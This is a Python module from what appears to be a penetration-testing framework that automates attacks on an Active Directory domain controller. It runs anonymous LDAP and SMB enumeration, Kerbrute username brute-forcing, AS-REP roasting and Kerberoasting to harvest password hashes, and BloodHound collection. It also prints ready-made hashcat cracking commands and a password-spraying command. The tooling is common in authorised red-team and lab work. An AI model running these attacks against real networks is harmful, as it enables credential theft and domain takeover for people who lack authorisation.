"""
Active Directory Reconnaissance Module

Domain enumeration, Kerberos attacks, and BloodHound collection.
"""

import re
from pathlib import Path

from .config import Config, WORDLISTS, TOOLS, TIMEOUTS
from .utils import (
    Console,
    ReconSession,
    Finding,
    Credential,
    run_command,
    safe_write_file,
    print_module_summary,
    validate_domain,
)


class ADRecon:
    """
    Active Directory reconnaissance.

    Performs domain enumeration, Kerberos attacks,
    and prepares data for BloodHound analysis.
    """

    def __init__(self, config: Config, session: ReconSession):
        self.config = config
        self.session = session
        self.target = config.target  # Domain Controller IP
        self.domain = config.domain or session.domain or ""
        self.output_dir = session.output_dir / "ad"
        self.output_dir.mkdir(parents=True, exist_ok=True)

        # Collected data
        self.users: list[str] = []
        self.groups: list[str] = []
        self.computers: list[str] = []
        self.spns: list[str] = []

    def run(self) -> ReconSession:
        """Run Active Directory reconnaissance."""
        Console.header(f"Active Directory Reconnaissance: {self.target}")

        # Get domain if not set
        if not self.domain:
            self._discover_domain()

        if not self.domain:
            Console.error("Domain not discovered. Please provide domain name.")
            self.domain = Console.prompt("Enter domain name (e.g., domain.local)")
            if not self.domain:
                return self.session

        try:
            validate_domain(self.domain)
        except ValueError as e:
            Console.error(str(e))
            return self.session

        Console.info(f"Target Domain: {self.domain}")
        self.session.domain = self.domain

        # Phase 1: Unauthenticated enumeration
        Console.subheader("Phase 1: Unauthenticated Enumeration")
        self._ldap_anonymous()
        self._smb_domain_info()

        # User enumeration
        if self.config.interactive:
            if Console.confirm("Run Kerbrute user enumeration?", default=True):
                self._kerbrute_enum()

        # AS-REP Roasting
        self._asrep_roast()

        # Phase 2: Authenticated enumeration (if credentials available)
        if self._has_valid_creds():
            Console.subheader("Phase 2: Authenticated Enumeration")
            self._authenticated_enum()
        elif self.config.interactive:
            Console.subheader("Phase 2: Authenticated Enumeration")
            if Console.confirm("Do you have domain credentials to test?"):
                self._get_credentials_from_user()
                if self._has_valid_creds():
                    self._authenticated_enum()

        # Print attack vectors
        self._suggest_attacks()

        # Print summary
        self._print_summary()

        # Save session
        self.session.save()

        return self.session

    def _discover_domain(self):
        """Attempt to discover domain name."""
        Console.info("Attempting to discover domain name...")

        # Try LDAP
        command = ["ldapsearch", "-x", "-H", f"ldap://{self.target}", "-b", "", "-s", "base",
                  "defaultNamingContext"]
        returncode, stdout, stderr = run_command(command, timeout=15)

        if returncode == 0 and "defaultNamingContext" in stdout:
            match = re.search(r"defaultNamingContext:\s*(.+)", stdout)
            if match:
                naming_context = match.group(1).strip()
                # Convert DC=domain,DC=local to domain.local
                parts = re.findall(r"DC=([^,]+)", naming_context, re.IGNORECASE)
                if parts:
                    self.domain = ".".join(parts)
                    Console.success(f"Discovered domain: {self.domain}")
                    return

        # Try SMB
        command = ["crackmapexec", "smb", self.target]
        returncode, stdout, stderr = run_command(command, timeout=15)

        if returncode == 0:
            domain_match = re.search(r"domain:(\S+)", stdout)
            if domain_match:
                self.domain = domain_match.group(1)
                Console.success(f"Discovered domain: {self.domain}")

    def _ldap_anonymous(self):
        """Attempt anonymous LDAP enumeration."""
        Console.info("Attempting anonymous LDAP bind...")

        # Base query
        command = [
            "ldapsearch", "-x", "-H", f"ldap://{self.target}",
            "-b", "", "-s", "base", "+"
        ]
        returncode, stdout, stderr = run_command(command, timeout=30)

        if returncode == 0 and stdout:
            ldap_file = self.output_dir / "ldap_anonymous.txt"
            safe_write_file(ldap_file, stdout)

            if "namingContexts" in stdout or "defaultNamingContext" in stdout:
                self.session.add_finding(Finding(
                    category="ad",
                    title="LDAP Anonymous Bind Allowed",
                    description="Anonymous LDAP queries are permitted",
                    severity="medium",
                ))
                Console.success("Anonymous LDAP bind successful!")

                # Try to enumerate users
                base_dn = self._get_base_dn()
                if base_dn:
                    self._ldap_enum_users(base_dn)
            else:
                Console.info("Anonymous LDAP bind limited or denied")
        else:
            Console.info("Anonymous LDAP bind denied")

    def _get_base_dn(self) -> str:
        """Get base DN from domain name."""
        if self.domain:
            parts = self.domain.split(".")
            return ",".join(f"DC={p}" for p in parts)
        return ""

    def _ldap_enum_users(self, base_dn: str):
        """Enumerate users via LDAP."""
        Console.info("Enumerating users via LDAP...")

        command = [
            "ldapsearch", "-x", "-H", f"ldap://{self.target}",
            "-b", base_dn, "(objectClass=user)", "sAMAccountName"
        ]
        returncode, stdout, stderr = run_command(command, timeout=60)

        if returncode == 0 and "sAMAccountName" in stdout:
            users = re.findall(r"sAMAccountName:\s*(\S+)", stdout)
            if users:
                self.users.extend(users)
                Console.finding("AD", f"Found {len(users)} users via LDAP")

                # Save user list
                users_file = self.output_dir / "ldap_users.txt"
                safe_write_file(users_file, "\n".join(users))

    def _smb_domain_info(self):
        """Get domain info via SMB."""
        Console.info("Getting domain info via SMB...")

        command = ["crackmapexec", "smb", self.target]
        returncode, stdout, stderr = run_command(command, timeout=30)

        if returncode == 0 and stdout:
            Console.finding("AD", "SMB info:")
            print(f"    {stdout.strip()}")

            # Parse info
            name_match = re.search(r"name:(\S+)", stdout)
            if name_match:
                self.session.hostname = name_match.group(1)

            os_match = re.search(r"\(([^)]*Windows[^)]*)\)", stdout)
            if os_match:
                Console.finding("AD", f"OS: {os_match.group(1)}")

    def _kerbrute_enum(self):
        """Enumerate users via Kerbrute."""
        Console.subheader("Kerbrute User Enumeration")

        # Select wordlist
        if self.config.interactive:
            choice = Console.menu(
                "Select user wordlist:",
                [
                    "Common usernames (top-usernames-shortlist)",
                    "Names (names.txt)",
                    "Custom wordlist",
                    "Skip Kerbrute"
                ]
            )
            match choice:
                case 0:
                    wordlist = WORDLISTS.get("users_common", "")
                case 1:
                    wordlist = WORDLISTS.get("users_names", "")
                case 2:
                    wordlist = Console.prompt("Enter wordlist path")
                case 3:
                    return
        else:
            wordlist = WORDLISTS.get("users_common", "")

        if not wordlist or not Path(wordlist).exists():
            Console.error(f"Wordlist not found: {wordlist}")
            return

        Console.info(f"Running Kerbrute with {Path(wordlist).name}...")
        output_file = self.output_dir / "kerbrute_users.txt"

        command = [
            "kerbrute", "userenum",
            "-d", self.domain,
            "--dc", self.target,
            wordlist,
            "-o", str(output_file)
        ]

        returncode, stdout, stderr = run_command(command, timeout=300)

        if returncode == 0:
            Console.success("Kerbrute enumeration complete")

            # Parse valid users
            valid_users = re.findall(r"VALID USERNAME:\s*(\S+)@", stdout)
            if valid_users:
                self.users.extend(valid_users)
                self.users = list(set(self.users))  # Deduplicate

                Console.finding("AD", f"Valid users found ({len(valid_users)}):")
                for user in valid_users[:15]:
                    print(f"    {user}")
                if len(valid_users) > 15:
                    print(f"    ... and {len(valid_users) - 15} more")

                self.session.add_finding(Finding(
                    category="ad",
                    title=f"Valid Domain Users ({len(valid_users)})",
                    description="Users enumerated via Kerberos",
                    severity="info",
                    data={"users": valid_users}
                ))

                # Save combined user list
                all_users_file = self.output_dir / "valid_users.txt"
                safe_write_file(all_users_file, "\n".join(self.users))

    def _asrep_roast(self):
        """Attempt AS-REP Roasting."""
        Console.subheader("AS-REP Roasting")

        # Use discovered users or wordlist
        if self.users:
            users_file = self.output_dir / "valid_users.txt"
            safe_write_file(users_file, "\n".join(self.users))
        else:
            users_file = Path(WORDLISTS.get("users_common", ""))
            if not users_file.exists():
                Console.warning("No user list available for AS-REP roasting")
                return

        Console.info("Checking for AS-REP roastable users...")
        output_file = self.output_dir / "asrep_hashes.txt"

        command = [
            TOOLS.get("GetNPUsers", "impacket-GetNPUsers"),
            f"{self.domain}/",
            "-dc-ip", self.target,
            "-usersfile", str(users_file),
            "-format", "hashcat",
            "-outputfile", str(output_file)
        ]

        returncode, stdout, stderr = run_command(command, timeout=120)

        # Check for hashes
        if output_file.exists() and output_file.stat().st_size > 0:
            with open(output_file) as f:
                hashes = f.read().strip().split("\n")

            Console.success(f"AS-REP roastable users found: {len(hashes)}")

            for h in hashes:
                # Extract username from hash
                user_match = re.search(r"\$([^$]+)\$", h)
                if user_match:
                    user = user_match.group(1)
                    self.session.add_finding(Finding(
                        category="ad",
                        title=f"AS-REP Roastable: {user}",
                        description="User has 'Do not require Kerberos preauthentication' set",
                        severity="high",
                        data={"user": user, "hash_file": str(output_file)}
                    ))
                    Console.warning(f"AS-REP Roastable user: {user}")

            Console.info(f"Hashes saved to {output_file}")
            Console.info("Crack with: hashcat -m 18200 asrep_hashes.txt rockyou.txt")
        else:
            Console.info("No AS-REP roastable users found")

    def _has_valid_creds(self) -> bool:
        """Check if we have valid domain credentials."""
        return any(c.valid and c.username for c in self.session.credentials)

    def _get_credentials_from_user(self):
        """Get credentials from user input."""
        username = Console.prompt("Username (DOMAIN\\user or user@domain)")
        password = Console.prompt("Password")

        if username and password:
            # Normalize username
            if "\\" in username:
                domain, user = username.split("\\", 1)
            elif "@" in username:
                user, domain = username.split("@", 1)
            else:
                user = username
                domain = self.domain

            # Test credentials
            Console.info("Testing credentials...")
            command = [
                "crackmapexec", "smb", self.target,
                "-u", user, "-p", password, "-d", domain
            ]
            returncode, stdout, stderr = run_command(command, timeout=30)

            if "+" in stdout or "Pwn3d!" in stdout:
                cred = Credential(
                    username=user,
                    password=password,
                    domain=domain,
                    source="user-provided",
                    valid=True
                )
                self.session.add_credential(cred)
                Console.success(f"Credentials valid: {domain}\\{user}")
            else:
                Console.error("Credentials invalid or access denied")

    def _authenticated_enum(self):
        """Perform authenticated enumeration."""
        cred = next((c for c in self.session.credentials if c.valid), None)
        if not cred:
            return

        user = cred.username
        password = cred.password
        domain = cred.domain or self.domain

        # Domain users
        Console.info("Enumerating domain users...")
        command = [
            "crackmapexec", "smb", self.target,
            "-u", user, "-p", password, "-d", domain,
            "--users"
        ]
        returncode, stdout, stderr = run_command(command, timeout=60)
        if returncode == 0:
            users_file = self.output_dir / "domain_users.txt"
            safe_write_file(users_file, stdout)

        # Domain groups
        Console.info("Enumerating domain groups...")
        command = [
            "crackmapexec", "smb", self.target,
            "-u", user, "-p", password, "-d", domain,
            "--groups"
        ]
        returncode, stdout, stderr = run_command(command, timeout=60)
        if returncode == 0:
            groups_file = self.output_dir / "domain_groups.txt"
            safe_write_file(groups_file, stdout)

        # Kerberoasting
        self._kerberoast(user, password, domain)

        # BloodHound collection
        if self.config.interactive:
            if Console.confirm("Run BloodHound collection?", default=True):
                self._bloodhound_collect(user, password, domain)

        # Share enumeration
        Console.info("Enumerating shares across domain...")
        command = [
            "crackmapexec", "smb", self.target,
            "-u", user, "-p", password, "-d", domain,
            "--shares"
        ]
        returncode, stdout, stderr = run_command(command, timeout=60)
        if returncode == 0:
            shares_file = self.output_dir / "domain_shares.txt"
            safe_write_file(shares_file, stdout)
            Console.finding("AD", "Domain shares:")
            print(stdout)

    def _kerberoast(self, user: str, password: str, domain: str):
        """Perform Kerberoasting."""
        Console.subheader("Kerberoasting")

        Console.info("Looking for Kerberoastable SPNs...")
        output_file = self.output_dir / "kerberoast_hashes.txt"

        command = [
            TOOLS.get("GetUserSPNs", "impacket-GetUserSPNs"),
            f"{domain}/{user}:{password}",
            "-dc-ip", self.target,
            "-request",
            "-outputfile", str(output_file)
        ]

        returncode, stdout, stderr = run_command(command, timeout=120)

        if output_file.exists() and output_file.stat().st_size > 0:
            with open(output_file) as f:
                hashes = f.read().strip().split("\n")

            Console.success(f"Kerberoastable SPNs found: {len(hashes)}")

            # Parse SPNs from output
            spns = re.findall(r"(\S+)\s+\S+\s+\S+\s+(\S+)", stdout)
            for spn_user, spn in spns:
                self.session.add_finding(Finding(
                    category="ad",
                    title=f"Kerberoastable: {spn_user}",
                    description=f"SPN: {spn}",
                    severity="high",
                    data={"user": spn_user, "spn": spn}
                ))
                Console.warning(f"Kerberoastable: {spn_user} ({spn})")

            Console.info(f"Hashes saved to {output_file}")
            Console.info("Crack with: hashcat -m 13100 kerberoast_hashes.txt rockyou.txt")
        else:
            Console.info("No Kerberoastable SPNs found")

    def _bloodhound_collect(self, user: str, password: str, domain: str):
        """Collect BloodHound data."""
        Console.subheader("BloodHound Collection")

        Console.info("Running bloodhound-python...")
        bloodhound_dir = self.output_dir / "bloodhound"
        bloodhound_dir.mkdir(exist_ok=True)

        command = [
            "bloodhound-python",
            "-d", domain,
            "-u", user,
            "-p", password,
            "-ns", self.target,
            "-c", "all",
            "--zip",
            "-o", str(bloodhound_dir)
        ]

        returncode, stdout, stderr = run_command(command, timeout=300)

        if returncode == 0:
            Console.success(f"BloodHound data collected in {bloodhound_dir}")
            Console.info("Import the .zip file into BloodHound for analysis")

            self.session.add_finding(Finding(
                category="ad",
                title="BloodHound Data Collected",
                description="Domain data collected for graph analysis",
                severity="info",
                data={"output_dir": str(bloodhound_dir)}
            ))
        else:
            Console.error(f"BloodHound collection failed: {stderr}")

    def _suggest_attacks(self):
        """Suggest attack vectors based on findings."""
        Console.subheader("Potential Attack Vectors")

        attacks = []

        # Check for AS-REP roastable
        asrep = [f for f in self.session.findings if "AS-REP" in f.title]
        if asrep:
            attacks.append(("AS-REP Cracking", "hashcat -m 18200 asrep_hashes.txt rockyou.txt"))

        # Check for Kerberoastable
        kerb = [f for f in self.session.findings if "Kerberoastable" in f.title]
        if kerb:
            attacks.append(("Kerberoast Cracking", "hashcat -m 13100 kerberoast_hashes.txt rockyou.txt"))

        # Check for null session
        null_sess = [f for f in self.session.findings if "Null Session" in f.title]
        if null_sess:
            attacks.append(("Relay Attack", "ntlmrelayx.py - SMB signing may be disabled"))

        # Password spraying (if we have users)
        if self.users:
            attacks.append(("Password Spraying",
                          f"crackmapexec smb {self.target} -u valid_users.txt -p 'Password1' --continue-on-success"))

        if attacks:
            for name, cmd in attacks:
                Console.warning(f"{name}:")
                print(f"    {cmd}")
        else:
            Console.info("No immediate attack vectors identified")
            Console.info("Consider: Password spraying, relay attacks, or further enumeration")

    def _print_summary(self):
        """Print AD recon summary."""
        print_module_summary("Active Directory Recon Summary", self.session, category_filter="ad")

        Console.info(f"DC: {self.target}")
        if self.users:
            Console.info(f"Users discovered: {len(self.users)}")


def run_ad_recon(
    session: ReconSession,
    domain: str = "",
    interactive: bool = True
) -> ReconSession:
    """
    Convenience function to run AD recon.

    Args:
        session: Existing ReconSession
        domain: Domain name (optional, will be discovered)
        interactive: Whether to prompt for user input

    Returns:
        Updated ReconSession
    """
    config = Config(
        target=session.target,
        domain=domain,
        output_dir=session.output_dir.parent,
        interactive=interactive,
    )

    recon = ADRecon(config, session)
    return recon.run()
